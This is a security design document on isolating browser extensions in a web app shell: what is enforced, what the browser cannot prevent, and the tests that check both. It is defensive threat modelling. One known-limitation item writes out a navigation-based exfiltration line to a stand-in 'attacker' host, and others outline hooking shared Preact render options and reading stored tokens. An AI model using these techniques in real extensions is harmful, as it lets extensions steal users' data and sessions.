# Extension isolation in the browser

Web parts of extensions run in the shell's own JavaScript realm, inside a Shadow DOM host. That is a deliberate trade for speed and a simple SDK; it is **not** a security boundary against code that is actively hostile. Trust comes from the install flow (signatures, approval of permissions, revocation), not from the browser sandbox. This page lists what the shell enforces, what it cannot, and the tests that pin both down (`tests/e2e/isolation.test.mjs`, which loads a deliberately hostile extension, `tests/e2e/fixtures/evil-ext`).

## What is enforced

| Attack | Defence | Where |
|---|---|---|
| Read or write another extension's DOM through `host.shadowRoot` | Roots are `closed`; only the shell holds them. `Element.prototype.attachShadow` is locked before any extension loads, so it cannot be wrapped to capture roots, and a host cannot get a second root. `host.innerText` does not expose shadow content. | `shell/app.ts`, `shell/boot.js` |
| CSS leak extension to shell, and shell to extension | Styles live in the extension's own root; global rules do not pierce it and its rules do not escape it. | e2e "CSS does not leak" |
| Prototype pollution, patching `Object`, `Array`, `Function`, `JSON`, `Promise`, ... | Built-ins and their prototypes are frozen in `boot.js` before the first extension runs. Assignments to a built-in throw `TypeError`. Ordinary per-object overrides such as `vnode.constructor = undefined` keep working (the "override mistake" repair, as in SES). | `shell/boot.js` |
| Replacing `window.fetch` to intercept the shell's API calls | `fetch` is locked non-writable. | `shell/boot.js` |
| Sending data to another origin (fetch, image, beacon, WebSocket, EventSource, script, `import()`, stylesheet, iframe, form post, worker) | `Content-Security-Policy` on the shell page: `default-src 'self'`, `connect-src 'self'`, `img-src 'self' data:`, `frame-src 'none'`, `form-action 'self'`, `object-src 'none'`, `base-uri 'none'`. | `core/server/httpapi/shell.go` |
| Open an absolute or traversing URL through the SDK | `ctx.api.fetch` accepts only `/v1/...` and the extension's own `/x/<id>/...`. | `packages/sdk/src/host.ts` |
| Embedding the shell in another site (clickjacking), reaching it through `window.opener` | `X-Frame-Options: DENY`, `frame-ancestors 'none'`, `Cross-Origin-Opener-Policy: same-origin`. | shell response headers |
| Reading another extension's private state through `ctx.points` | Extension points are the only channel. The owner receives only contributions that passed its JSON Schema and that its manifest declared; a contributor needs a declared `dependencies[].points` entry and the shell checks `provides` ownership. Handlers get frozen copies, never roots or contexts. The registry is lazy-loaded and refuses (`noPoints`) when no enabled extension declares points. The server re-validates every contribution. | `packages/sdk/src/points.ts`, `core/server/extdeps` |
| Reading boot data and the auth header factory from `window` | `window.__NEBULA__` is deleted once the shell has read it. | `shell/app.ts` |

## What the browser model cannot prevent

These are properties of running third party code in the same document. They are tested as "KNOWN LIMITATION" so a change in either direction is noticed.

1. **Reading the shell DOM.** Extension code can `document.querySelector` anything outside shadow roots (nav, other light-DOM content). Shadow DOM isolates CSS and accidents, not intent.
2. **Global styles.** An extension can append a `<style>` to `document.head` and restyle the shell (UI redress, hiding content).
3. **Origin storage.** `localStorage`, `sessionStorage`, IndexedDB and cookies readable by JavaScript are shared by every extension and the shell. In particular a bearer token the shell keeps in `sessionStorage` (the `#token=` login used for development and API tokens) is readable. Production deployments authenticate with the `HttpOnly` session cookie, which scripts cannot read. `ctx.storage` (per extension namespace) is not implemented yet and fails closed.
4. **Navigation based exfiltration.** CSP cannot stop `location.href = "https://attacker/?" + data`, `window.open`, or clicking a link. A malicious extension can send small amounts of data this way.
5. **Same-origin API calls with the user's session.** An extension can call any `/v1` endpoint the user may call (the `ctx.api` path check is a guard rail, not a boundary: `fetch("/v1/...")` works). Server side, scopes, tenant isolation, approvals and the audit log still apply; the extension's declared permissions gate the WASM host, not the REST API.
6. **CSP and inline script.** `script-src` needs `'unsafe-inline'` because the import map is built in the page from `/v1/boot`. Injected markup would therefore run; extensions must not be able to inject markup into the shell (they only get their own root). Moving the import map to a server rendered nonce is a future hardening.
7. **Fresh realms.** `about:blank` iframes (not blocked by `frame-src`) give access to unfrozen built-ins in a new realm. Those objects cannot be passed to shell code without the shell choosing to use them, and the iframe inherits the CSP, so it gains no network access.
8. **Denial of service.** A busy loop or large allocation freezes the tab. Nothing in the browser model prevents it.

## Shared kit (X23): one Preact for extensions, a private one for the shell

`preact` and the `@nebula/ui` entries are served once (`/_shell/kit-*.js`, content hashed, immutable, identical bytes for every tenant) and reached by extensions through the import map. That makes `preact.options` (the render hooks `vnode`, `diffed`, `event`, `_hook`, ...) and `Component.prototype` global state shared by every extension. Threat (R31-01): an extension sets `options.vnode`/`diffed`/`event` and sees or rewrites the vnodes, props and event handlers of whoever renders next, for example the confirm dialog, password and token inputs, or another extension's forms. Closed shadow roots and frozen built-ins do not help, the attack is in the module graph. Measures:

1. **The shell never renders on the shared copy.** Its own views (sign-in, token reveal, confirm and approval dialogs, settings, admin, agent panel, Home) run on a private Preact and kit bundled into the shell chunks. An extension that hooks the shared `options` therefore observes only extension vnodes.
2. **Both copies are sealed before any extension is imported.** `shell/app.ts` awaits `sealPreact` in `loadExtension`: it evaluates the private copy (`shell/kit/private.ts`, which also initialises hooks) and the shared `preact`, `preact/hooks` and `preact/jsx-runtime`, then freezes `options`, `Component` and `Component.prototype` (`shell/kit/seal.ts`; the prototype's properties become accessors so `instance.render = ...` and `instance.constructor = ...` keep working, the same repair boot.js applies to built-ins). Extensions can import the shell's chunks by URL; they only find sealed objects. Assignment throws a `TypeError` in strict module code.
3. **Kit modules are stateless and immutable.** No sheet or registry is shared between roots (each root adopts its own constructed stylesheet, so restyling one root cannot touch another), and exported tables (`ICONS`, `field`, `RANGE_PRESETS`) are frozen. `packages/ui/test/shared.spec.tsx` fails when a kit entry exports a mutable object.
4. **The import map entries for the kit are written after the boot payload's**, so a payload cannot redirect `preact` or `@nebula/ui`.
5. **Tests**: `tests/e2e/isolation.test.mjs` ("an extension cannot hook Preact rendering") runs the hostile fixture, which tries to set every `options` hook, patch `Component.prototype`, the kit exports and `ICONS`, and crawls the shell's chunks for writable Preact options; it asserts that everything throws and that no hook it installed ever saw a vnode, event or hook call while a shell view rendered. Removing the freeze in `seal.ts` makes it fail.

Residual: extensions still share the one extension Preact with each other. Sealed `options` stop them from hooking it, but an extension can still use the public API of the shared module (render into its own root, use `createContext`). Extensions that need their own instance build with `--bundle-kit`.

## Consequences

- Install extensions you trust, signed and with their permissions reviewed. The store enforces this; the browser does not.
- Anything that must hold against hostile code belongs on the server (WASM host with capability checks, scopes, tenant isolation) or in a sandboxed `<iframe sandbox>` with a postMessage bridge. The latter is the planned isolation level `iframe` for extensions that need it; the manifest field `web.isolation` reserves it.
- Polyfills or libraries that assign to built-ins (`Array.prototype.x = ...`) fail under the frozen intrinsics. Ship them as ES modules with no global patching.
